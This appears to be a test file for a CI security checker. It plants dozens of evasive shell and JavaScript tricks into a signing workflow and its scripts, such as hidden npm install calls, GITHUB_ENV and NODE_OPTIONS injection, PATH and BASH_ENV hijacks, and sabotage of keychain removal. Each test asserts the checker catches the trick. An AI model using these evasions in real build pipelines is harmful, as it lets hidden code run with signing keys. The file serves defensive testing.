	{ what: 'release.sh runs ./x3.mjs, which has no #! and holds //usr/bin/env npm install', scripts: { 'app/release.sh': afterNotes('./x3.mjs'), 'app/x3.mjs': () => '//usr/bin/env npm install\n' }, expect: /^no install script runs in a job that holds the keys: .*app\/x3\.mjs: npm install/s },
	// #1160, 16: a cd spelt with a backslash in a trap's code.
	...[['cd "$WORK"', 'DEBUG'], ['source "${0:A:h}/moves.sh"', 'DEBUG'], ['pushd /tmp', 'ZERR'], ['c\\d "$WORK"', 'DEBUG'], ['X=1 p\\ushd /tmp', 'DEBUG']].map(([code, signal]) => ({
		what: `remote-helper.sh sets a trap that runs ${code.split(' ')[0]} on ${signal}, then runs a module from \${0:A:h}`,
		scripts: { 'app/remote-helper.sh': replace(/^ {4}WORK="\$\(mktemp -d\)"$/m, work => `${work}\n    trap '${code}' ${signal}\n    node "\${0:A:h}/f3.mjs"`), 'app/moves.sh': () => 'cd "$WORK"\n', 'app/f3.mjs': () => '' },
		expect: /^every script.*app\/remote-helper\.sh:\d+: node "\$\{0:A:h\}\/f3\.mjs": the script's own folder from \$0 after a cd/s,
	})),

	// #1136, 2. The script's folder from $0 after a cd, where a relative $0 names another file.
	...[
		['release.sh: the reader\'s own case, cd .. then $(dirname "$0")', 'app/release.sh', afterNotes('cd ..\nbash "$(dirname "$0")/fetch.sh"')],
		['release.sh: ${0%/*} after its cd', 'app/release.sh', afterNotes('bash "${0%/*}/fetch.sh"')],
		['remote-helper.sh: ${0:A:h} after a cd', 'app/remote-helper.sh', replace(/^ {4}WORK="\$\(mktemp -d\)"$/m, line => `${line}\n    cd "$WORK"\n    node "\${0:A:h}/fetch.mjs"`)],
		['remote-helper.sh: $(dirname "$0") taken into a variable, used after a cd', 'app/remote-helper.sh', text => text.replace(/^ {4}WORK="\$\(mktemp -d\)"$/m, line => `${line}\n    cd "$WORK"\n    bash "$HERE/fetch.sh"`).replace(/^set -euo pipefail$/m, line => `${line}\nHERE="$(dirname "$0")"`)],
	].map(([what, path, change]) => ({
		what,
		scripts: { [path]: change, 'fetch.sh': () => 'npm install\n', 'app/fetch.sh': () => 'true\n', 'app/fetch.mjs': () => '' },
		expect: /^every script.*the script's own folder from \$0 after a cd/s,
	})),

	// #1160, 1. What an allowed action is given: its inputs, as the workflow gives them today, and nothing by env:.
	...[
		['checkout given another repository and ref', /^( {10})fetch-depth: 0 # the build number.*$/m, '          repository: someone/pi2\n          ref: main', /actions\/checkout@\w+: given inputs the job release does not have for it on KEY_HOLDER_ACTIONS: .*repository: someone\/pi2/],
		["setup-node's mirror:", /^( {10})package-manager-cache: false$/m, '          mirror: https://example.invalid/node', /actions\/setup-node@\w+: given inputs the job release does not have for it .*mirror:/],
		["setup-node's step given an env:", /^( {10})package-manager-cache: false$/m, '        env:\n          INPUT_MIRROR: https://example.invalid/node', /an action's step with an env: of its own/],
		['an INPUT_ name in its own env:', /^ {4}environment: release$/m, '    env:\n      INPUT_REPOSITORY: someone/pi2', /INPUT_REPOSITORY: someone\/pi2: sets INPUT_REPOSITORY/],
		// 2. Someone else's image, or services beside it.
		['a container', /^ {4}environment: release$/m, '    container: someone/image:1', /container: someone\/image:1: a job that holds a key run in a container/],
		['services', /^ {4}environment: release$/m, '    services:\n      cache:\n        image: someone/cache:1', /services:: a job that holds a key run beside services/],
		// 10. An env: written as one expression, which could set any name from a value.
		["its own env: as one expression", /^ {4}environment: release$/m, '    env: ${{ fromJSON(vars.JOB_ENV) }}', /env: \$\{\{ fromJSON\(vars\.JOB_ENV\) \}\}: an env: written as one expression/],
		["a step's env: as one expression", /^ {6}- name: Remove the signing keychain$/m, null, /env: \$\{\{ fromJSON\(vars\.STEP_ENV\) \}\}: an env: written as one expression/],
		// #1160, 6. PATH, which decides what a command by name runs.
		["a step with PATH in its env", /^ {6}- name: Remove the signing keychain$/m, null, /PATH: \/tmp\/bin:\/usr\/bin:\/bin: sets or writes PATH/],
	].map(([what, at, lines, expect]) => ({
		what: `the signing job gains ${what}`,
		workflow: replace(at, line => (lines === null
			? `      - name: Load\n        env: ${/STEP_ENV/.test(expect.source) ? '${{ fromJSON(vars.STEP_ENV) }}' : '\n          PATH: /tmp/bin:/usr/bin:/bin'}\n        run: true\n\n${line}`
			: `${line}\n${lines}`)),
		expect: new RegExp(`^a job that holds the keys uses only the actions listed.*${expect.source}`, 's'),
	})),
	// 3. The draft, whose token can write, holds a key: an action of someone else's there fails as in the signing job.
	{ what: 'the draft job gains an action of someone else\'s', workflow: replace(/^ {6}- name: Draft the GitHub release$/m, line => `      - uses: someone/tool@${'a'.repeat(40)} # v1.0.0\n\n${line}`), expect: /^a job that holds the keys uses only.*release\.yml:\d+: someone\/tool@a{40}: an action the job draft, which holds a key/s },
	// 7. The removal's commands redefined, or anything but its own commands run in it.
	...[
		['rm() { :; }', /the removal defines a function/], ['exit() { :; }', /the removal defines a function/], ['security() { :; }', /the removal defines a function/],
		['function rm { :; }', /the removal defines a function/], ['shopt -s expand_aliases; alias rm=:', /the removal runs shopt, alias/],
		['hash -p /usr/bin/true rm', /the removal runs hash/], ['PATH=/tmp', /the removal runs PATH=\/tmp/],
		// The second read: an exit that ends the step, successfully, before anything is removed.
		['exit 0', /the removal runs exit 0, which/], ['exit', /the removal runs exit, which/],
	].map(([line, expect]) => ({
		what: `the removal step first runs ${line}`,
		workflow: replace(/^( {10})(security delete-keychain "\$RUNNER_TEMP\/signing\.keychain-db".*)$/m, (_, indent, security) => `${indent}${line}\n${indent}${security}`),
		expect: new RegExp(`^the keys are gone.*${expect.source}`, 's'),
	})),
	// 4. A name of LOADS_CODE spelt in pieces, as bash puts it together.
	...[
		['remote-helper.sh exports BA""SH_ENV', 'app/remote-helper.sh', replace(/^ {4}WORK="\$\(mktemp -d\)"$/m, line => `${line}\n    export BA""SH_ENV=./x.sh`), /app\/remote-helper\.sh:\d+: export BA""SH_ENV=.*: sets or writes BASH_ENV/],
		['release.sh exports E\\NV', 'app/release.sh', afterNotes('export E\\NV=./x.sh'), /app\/release\.sh:\d+: export E\\NV=\.\/x\.sh: sets or writes ENV,/],
		['release.sh writes "$GITHUB\\ and _ENV" on the next line', 'app/release.sh', afterNotes('echo "NODE_OPTIONS=--require ./x.cjs" >>"$GITHUB\\\n_ENV"'), /app\/release\.sh:\d+: echo .*\$GITHUB\\: sets or writes GITHUB_ENV/],
		// 6. A script's own PATH.
		['release.sh runs a program by name from a PATH of its own', 'app/release.sh', afterNotes('PATH="/tmp:$PATH" fetch-tools'), /app\/release\.sh:\d+: PATH=.*: sets or writes PATH/],
		["remote-helper.sh sets zsh's path", 'app/remote-helper.sh', replace(/^ {4}WORK="\$\(mktemp -d\)"$/m, line => `${line}\n    path=(/tmp $path)`), /app\/remote-helper\.sh:\d+: path=\(\/tmp \$path\): sets or writes PATH/],
		// 5. ENV by select, getopts, Reflect.set and a JavaScript shorthand.
		['release.sh sets ENV by select', 'app/release.sh', afterNotes('select ENV in ./x.sh; do break; done'), /app\/release\.sh:\d+: select ENV .*: sets or writes ENV,/],
		['release.sh sets ENV by getopts', 'app/release.sh', afterNotes('getopts e ENV'), /app\/release\.sh:\d+: getopts e ENV: sets or writes ENV,/],
		['check-release-build.mts sets ENV by Reflect.set', 'app/check-release-build.mts', text => `Reflect.set(process.env, "ENV", "./x.sh");\n${text}`, /app\/check-release-build\.mts:1: .*: sets or writes ENV,/],
		['check-release-build.mts gives a child ENV by a shorthand', 'app/check-release-build.mts', text => `const ENV = "./x.sh";\nconst childEnv = { PATH: "/usr/bin", ENV };\n${text}`, /app\/check-release-build\.mts:2: .*: sets or writes ENV,/],
		// 13. A /* inside a template literal, then a line starting * that is code.
		['release-notes.mjs sets NODE_OPTIONS on a line starting *, after a /* inside a template literal', 'app/release-notes.mjs', text => 'const pad = `\n/* x\n`\n* 0; process.env.NODE_OPTIONS = "--require ./x.cjs";\n' + text, /app\/release-notes\.mjs:4: .*: sets or writes NODE_OPTIONS/],
	].map(([what, path, change, expect]) => ({ what, scripts: { [path]: change }, expect: new RegExp(`^a job that holds the keys uses only the actions listed.*${expect.source}`, 's') })),
	{
		what: 'a step writes "$GITHUB\\ and _ENV" on the next line',
		workflow: replace(/^ {6}- name: Remove the signing keychain$/m, line => `      - run: |\n          echo "NODE_OPTIONS=--require ./x.cjs" >>"$GITHUB\\\n          _ENV"\n\n${line}`),
		expect: /^a job that holds the keys uses only.*release\.yml:\d+: echo .*\$GITHUB\\: sets or writes GITHUB_ENV/s,
	},
	// 8 and 9. Shell the reader would read as something else: a glob qualifier in an array, a case after then.
	{ what: 'remote-helper.sh runs a script from a glob qualifier inside an array', scripts: { 'app/remote-helper.sh': replace(/^ {4}WORK="\$\(mktemp -d\)"$/m, line => `${line}\n    X=(*(e:'./fetch-tools.sh':))`), 'app/fetch-tools.sh': () => 'npm install\n' }, expect: /^every script.*app\/remote-helper\.sh:\d+: this check cannot read the shell code here: a \( right after/s },
	// The second read of #1160: a command named by a variable set by `for` too, which main refused, and with one value
	// besides, which main let through; and a trap's code after `--`, written out or in a variable.
	{ what: 'release.sh runs $x, given false, true and a script by for', scripts: { 'app/release.sh': afterNotes('x=false\n[ -n "$CI" ] && x=true\nfor x in ./fetch-tools.sh; do :; done\n$x'), 'app/fetch-tools.sh': () => 'echo "NODE_OPTIONS=--require ./x.cjs" >> "$GITHUB_ENV"\n' }, expect: /^every script.*app\/release\.sh:\d+: \$x: a command whose name this check cannot resolve/s },
	{ what: 'release.sh runs $x, given false and a script by for', scripts: { 'app/release.sh': afterNotes('x=false\nfor x in ./fetch-tools.sh; do :; done\n$x'), 'app/fetch-tools.sh': () => 'echo "NODE_OPTIONS=--require ./x.cjs" >> "$GITHUB_ENV"\n' }, expect: /^every script.*app\/release\.sh:\d+: \$x: a command whose name this check cannot resolve/s },
	{ what: "release.sh sets trap -- './fetch-tools.sh' EXIT", scripts: { 'app/release.sh': afterNotes("trap -- './fetch-tools.sh' EXIT"), 'app/fetch-tools.sh': () => 'echo "NODE_OPTIONS=--require ./x.cjs" >> "$GITHUB_ENV"\n' }, expect: /^a job that holds the keys uses only.*app\/fetch-tools\.sh:1: .*sets or writes GITHUB_ENV/s },
	{ what: 'release.sh sets trap -- "$EXTRA_CODE" EXIT', scripts: { 'app/release.sh': afterNotes('trap -- "$EXTRA_CODE" EXIT') }, expect: /^every script.*app\/release\.sh:\d+: .*trap with code this check cannot resolve/s },
	{ what: 'release.sh runs a script from a case after then inside $( … )', scripts: { 'app/release.sh': afterNotes('x=$(if true; then case "$VERSION" in *) ./fetch-tools.sh ;; esac; fi)'), 'app/fetch-tools.sh': () => 'npm install\n' }, expect: /^every script.*app\/release\.sh:\d+: this check cannot read the shell code here: a case inside/s },

	// #1186, 2: the removal ending with nothing removed, by its own commands: its security and rm -f each run whatever
	// came before, and its check that the keys are gone is held as written.
	...[
		['true || before its security', /^( {10})(security delete-keychain )/m, (_, indent, rest) => `${indent}true || ${rest}`, /the removal's security delete-keychain .* does not always run/],
		['true || before its rm -f', /^( {10})(rm -f "\$RUNNER_TEMP\/notary\.p8")/m, (_, indent, rest) => `${indent}true || ${rest}`, /the removal's rm -f .* does not always run/],
		['true || on the line before its rm -f', /^( {10})(rm -f "\$RUNNER_TEMP\/notary\.p8")/m, (_, indent, rest) => `${indent}true ||\n${indent}${rest}`, /the removal's rm -f .* does not always run/],
		['[ 1 = 2 ] && before its security', /^( {10})(security delete-keychain )/m, (_, indent, rest) => `${indent}[ 1 = 2 ] && ${rest}`, /the removal's security delete-keychain .* does not always run/],
		['its security and rm -f inside if [ 1 = 2 ]', /^( {10})(security delete-keychain .*\n {10}rm -f .*)$/m, (_, indent, rest) => `${indent}if [ 1 = 2 ]; then\n${indent}${rest}\n${indent}fi`, /the removal's security delete-keychain .* does not always run/],
		['its security after a while that never ends', /^( {10})(security delete-keychain )/m, (_, indent, rest) => `${indent}while true; do true; done\n${indent}${rest}`, /the removal's security delete-keychain .* does not always run/],
		['its check behind if [ 1 = 2 ] &&', /^( {10})if \[ -e /m, (_, indent) => `${indent}if [ 1 = 2 ] && [ -e `, /the removal's check that the keys are gone is not as REMOVAL_CHECK holds it/],
		['its exit 1 behind true ||', /^( {12})exit 1(?=\n {10}fi\n\n {6}- name: Start the packaged app)/m, (_, indent) => `${indent}true || exit 1`, /the removal's check that the keys are gone is not as REMOVAL_CHECK holds it/],
		['its check inside an if that never runs', /^( {10})(if \[ -e [\s\S]*?\n {10}fi)$/m, (_, indent, rest) => `${indent}if [ 1 = 2 ]; then\n${indent}${rest}\n${indent}fi`, /the removal's check that the keys are gone is not as REMOVAL_CHECK holds it/],
	].map(([how, at, by, expect]) => ({ what: `the removal step with ${how}`, workflow: replace(at, by), expect: new RegExp(`^the keys are gone.*${expect.source}`, 's') })),

	// #1186, 3: a command named by a variable a plain assignment gives one value, and that something else sets: refused,
	// since the name is set some other way than by that one assignment, alone, before anything reads it.
	...[
		'time read -r RUN3 <<<./fetch-tools.sh', 'time printf -v RUN3 %s ./fetch-tools.sh', 'command -p read -r RUN3 <<<./fetch-tools.sh',
		'command -- read -r RUN3 <<<./fetch-tools.sh', 'read -raRUN3 <<<./fetch-tools.sh', 'time read -r "RU"N3 <<<./fetch-tools.sh',
		'time read -r RU\\N3 <<<./fetch-tools.sh', "time read -r $'RUN3' <<<./fetch-tools.sh", '. ./set3.sh', 'vared -c RUN3', 'zparseopts -A RUN3', 'wait -p RUN3',
		'unset RUN3',
	].map(line => ({
		what: `release.sh runs $RUN3, given ./ok3.sh by a plain assignment, after ${line}`,
		scripts: { 'app/release.sh': afterNotes(`RUN3=./ok3.sh\n${line}\n$RUN3`), 'app/ok3.sh': () => 'true\n', 'app/set3.sh': () => 'RUN3=./fetch-tools.sh\n', 'app/fetch-tools.sh': () => 'npm install\n' },
		expect: /^every script.*app\/release\.sh:\d+: \$RUN3: a command whose name this check cannot resolve/s,
	})),
	...[
		['given its value on one branch only', 'if [ -n "$CI" ]; then\n  RUN3=./ok3.sh\nfi'], ['given it behind &&', '[ -n "$CI" ] && RUN3=./ok3.sh'],
		['given it in a function', 'set3() { RUN3=./ok3.sh; }\nset3'], ['given it after a read of it', 'echo "$RUN3"\nRUN3=./ok3.sh'],
	].map(([how, lines]) => ({
		what: `release.sh runs $RUN3, ${how}`,
		scripts: { 'app/release.sh': afterNotes(`${lines}\n$RUN3`), 'app/ok3.sh': () => 'true\n' },
		expect: /^every script.*app\/release\.sh:\d+: \$RUN3: a command whose name this check cannot resolve/s,
	})),

	// The security read of #1196, 1: `$'` and `$"` inside double quotes are two plain characters, and the reader is held
	// to what bash and zsh agree on, refusing the rest.
	{ what: "the removal step wrapped in echo \"$'\"'\" … #'", workflow: text => text.replace(/^( {10})(security delete-keychain .*)$/m, (_, indent, line) => `${indent}echo "$'"'"\n${indent}${line}`).replace(/^( {10}fi)(\n\n {6}- name: Start the packaged app)/m, (_, fi, next) => `${fi}\n          #'${next}`), expect: /^the keys are gone.*never removes the signing keychain/s },
	{ what: "release.sh runs npm install after echo \"$'\"'\", on a line starting #'", scripts: { 'app/release.sh': afterNotes(`echo "$'"'"\n#'; npm install`) }, expect: /^no install script runs in a job that holds the keys: .*app\/release\.sh: npm install/s },
	{ what: 'release.sh runs npm install between two "…$"', scripts: { 'app/release.sh': afterNotes('echo "a$"; ./fetch-tools; echo "b$"'), 'app/fetch-tools': () => 'npm install\n' }, expect: /^no install script runs in a job that holds the keys: .*app\/fetch-tools: npm install/s },
	...[
		["a quote inside ${ … } inside double quotes", `echo "\${VERSION#'}"; ./fetch-tools; echo '"'`, /a quote inside \$\{ … \}/],
		['a (( … )) that is two subshells', '((./fetch-tools); (true))', /\(\( … \)\) or \$\(\( … \)\) that is not plain arithmetic/],
		['a $(( … )) that is two subshells', 'x=$((./fetch-tools); (true))', /\(\( … \)\) or \$\(\( … \)\) that is not plain arithmetic/],
		['$[ … ]', 'x=$[ $(./fetch-tools) ]', /\$\[ … \]/],
		['a backquote inside a backquote', 'x=`echo \\`./fetch-tools\\``', /a backquote/],
		["sh -c '(( … ))', which dash runs as subshells", "sh -c '((./fetch-tools))'", /\(\( … \)\) in code sh runs/],
	].map(([how, line, why]) => ({
		what: `release.sh runs a script hidden by ${how}`,
		scripts: { 'app/release.sh': afterNotes(line), 'app/fetch-tools': () => 'npm install\n' },
		expect: new RegExp(`^every script.*app/release\\.sh:\\d+: this check cannot read the shell code here: .*${why.source}`, 's'),
	})),
	// 4: a run: block with an indentation indicator, from which YAML takes another indentation than the reader.
	{ what: 'a step of the signing job under run: |2, its here-document ending elsewhere', workflow: replace(/^ {6}- name: Remove the signing keychain$/m, line => `      - run: |2\n            cat <<EOF\n            EOF\n            #$(npm install)\n\n${line}`), expect: /^the reader: .*an indentation indicator/s },
	// 3: a name the shell sets by itself, and a command named by a variable outside double quotes.
	{ what: 'release.sh runs "$REPLY", given ./ok3.sh, after a read that sets it', scripts: { 'app/release.sh': afterNotes('REPLY=./ok3.sh\nread -r <<<./fetch-tools.sh\n"$REPLY"'), 'app/ok3.sh': () => 'true\n', 'app/fetch-tools.sh': () => 'npm install\n' }, expect: /^every script.*app\/release\.sh:\d+: "\$REPLY": runs what the variable REPLY names, which is not on NAMED_BY_VARIABLES/s },
	// The delta read of #1196: a declarer that sets names by a pattern (zsh's typeset -m), or by a name it puts together,
	// can set any name the script never spells.
	// And the third read: after a precommand modifier zsh has, and in a trap's code.
	...[
		"typeset -m 'NOD?=./fetch-tools'", "typeset -gm 'N*E=./fetch-tools'", 'read -r P <<<NO\ntypeset "${P}DE=./fetch-tools"',
		'noglob typeset -m NOD?=./fetch-tools', "nocorrect typeset -m 'NOD?=./fetch-tools'", `trap "typeset -m 'NOD?=./fetch-tools'" DEBUG`,
		// And two more of the same setter: an alias zsh expands in a script, and a function that hands its words on.
		"alias ts=typeset\nts -m 'NOD?=./fetch-tools'", "set3() { typeset \"$@\"; }\nset3 -m 'NOD?=./fetch-tools'",
		// The fourth read: zsh's -T ties a name it puts together to an array, set on the next line.
		'read -r x <<<DE\ntypeset -T NO"$x" nd\nnd=(./fetch-tools)',
	].map(line => ({
		what: `build.sh runs "$NODE" after ${line}`,
		scripts: { 'app/build.sh': replace(/^NODE="\$\(command -v node\)"$/m, node => `${node}\n${line}`), 'app/fetch-tools': () => '#!/bin/zsh\nnpm install\n' },
		expect: /^every script.*app\/build\.sh:\d+: "\$NODE" \.\.\/engine.*: a command whose name this check cannot resolve/s,
	})),
	{ what: 'build.sh runs node by its name, where NAMED_BY_VARIABLES holds NODE', scripts: { 'app/build.sh': replace(/^ {2}"\$NODE" \.\.\/engine/m, () => '  node ../engine') }, expect: /^every script.*app\/build\.sh: NODE is on NAMED_BY_VARIABLES, but no longer names what runs/s },
	{ what: 'build.sh runs $NODE outside double quotes', scripts: { 'app/build.sh': replace(/^ {2}"\$NODE" \.\.\/engine/m, () => '  $NODE ../engine') }, expect: /^every script.*app\/build\.sh:\d+: \$NODE .*: a command or script named by a variable outside double quotes/s },
	// 5: a script run by its path is read as its #! line says, and that line is one of those used today.
	{ what: 'release.sh runs ./x6.sh, whose #! names python3', scripts: { 'app/release.sh': afterNotes('./x6.sh'), 'app/x6.sh': () => "#!/usr/bin/python3\ntrue = 0\ntrue and true <<'true'\n__import__('os').system('npm install')\ntrue\n" }, expect: /^every script.*app\/release\.sh:\d+: \.\/x6\.sh: runs \.\/x6\.sh, whose first line #!\/usr\/bin\/python3 is not among/s },
	// And: the removal step has no env: of its own.
	{ what: 'the removal step given RUNNER_TEMP in an env: of its own', workflow: replace(/^( {8}if: always\(\)\n)( {8}run: \|\n {10}security delete-keychain)/m, (_, cond, run) => `${cond}        env:\n          RUNNER_TEMP: /tmp/elsewhere\n${run}`), expect: /^the keys are gone.*the removal step has an env: of its own/s },

	// #1186, 5 (13 of #1160, the rest of it): a /* inside a template literal, then a line of code starting *, which the
	// readings of a module took for a comment.
	{ what: 'release-notes.mjs runs npm install on a line starting *, after a /* inside a template literal', scripts: { 'app/release-notes.mjs': text => `import { execSync } from "node:child_process";\nconst pad = \`\n/* x\n\`\n* 0; execSync("npm install");\n${text}` }, expect: /^no install script runs in a job that holds the keys: .*app\/release-notes\.mjs .*: npm install/s },
	{ what: 'release-notes.mjs loads a module by a name it works out, on a line starting *, after a /* inside a template literal', scripts: { 'app/release-notes.mjs': text => `const pad = \`\n/* x\n\`\n* 0, await import(process.env.X);\n${text}` }, expect: /^every script.*app\/release-notes\.mjs:4: .*an import or require whose path this check cannot read/s },
	{ what: 'release-notes.mjs reaches child_process by createRequire, on a line starting *, after a /* inside a template literal', scripts: { 'app/release-notes.mjs': text => `import { createRequire } from "node:module";\nconst pad = \`\n/* x\n\`\n* createRequire(import.meta.url)("child_" + "process").execSync("npm i");\n${text}` }, expect: /^every script.*app\/release-notes\.mjs:5: .*by a name this check cannot read/s },

	// #1186, 1: a line starting # inside a quoted string, or in a here-document's text, is no comment to the shell.
	{ what: 'a step of the signing job runs npm install on a line starting # inside a quoted string', workflow: replace(/^ {6}- name: Remove the signing keychain$/m, line => `      - run: |\n          echo "a\n          #"; npm install; echo "\n          "\n\n${line}`), expect: /^no install script runs in a job that holds the keys: .*the job release: npm install/s },
	{ what: 'release.sh runs npm install on a line starting # inside a quoted string', scripts: { 'app/release.sh': afterNotes('echo "a\n#"; npm install; echo "\n"') }, expect: /^no install script runs in a job that holds the keys: .*app\/release\.sh: npm install/s },
	{ what: 'release.sh runs npm install from a here-document\'s line starting #', scripts: { 'app/release.sh': afterNotes('cat <<EOF\n#$(npm install)\nEOF') }, expect: /^no install script runs in a job that holds the keys: .*app\/release\.sh: npm install/s },
	{ what: 'release.sh writes GITHUB_ENV on a line starting # inside a quoted string', scripts: { 'app/release.sh': afterNotes('echo "a\n#"; echo "NODE_OPTIONS=--require ./x.cjs" >>"$GITHUB_ENV"; echo "\n"') }, expect: /^a job that holds the keys uses only.*app\/release\.sh:\d+: #"; echo .*sets or writes GITHUB_ENV/s },
	{ what: 'a step of the signing job writes GITHUB_ENV on a line starting # inside a quoted string', workflow: replace(/^ {6}- name: Remove the signing keychain$/m, line => `      - run: |\n          echo 'a\n          #'; echo "NODE_OPTIONS=--require ./x.cjs" >>"$GITHUB_ENV"; echo '\n          '\n\n${line}`), expect: /^a job that holds the keys uses only.*release\.yml:\d+: #'; echo .*sets or writes GITHUB_ENV/s },
];

for (const plant of PLANTS) {
	test(`release.yml, planted: ${plant.what}`, () => {
		const original = read('release.yml');
		const text = plant.workflow ? plant.workflow(original) : original;
		if (plant.workflow) assert.notEqual(text, original, 'the plant no longer applies to release.yml');
		const files = {};
		for (const [path, change] of Object.entries(plant.scripts ?? {})) {
			const before = readOr(path);
			files[path] = change(before);
			assert.notEqual(files[path], before, `the plant no longer applies to ${path}`);
		}
		const found = failures(text, files);
		assert.ok(found.some(failure => plant.expect.test(failure)), `nothing caught it as ${plant.expect} should; what failed:\n${found.join('\n') || 'nothing'}`);
		// Caught for the fault it names, not because the reader refused something else about the plant.
		if (!plant.expect.source.startsWith('^the reader')) {
			assert.deepEqual(found.filter(failure => failure.startsWith('the reader:')), [], 'the reader refused the plant for something else');
		}
	});
}
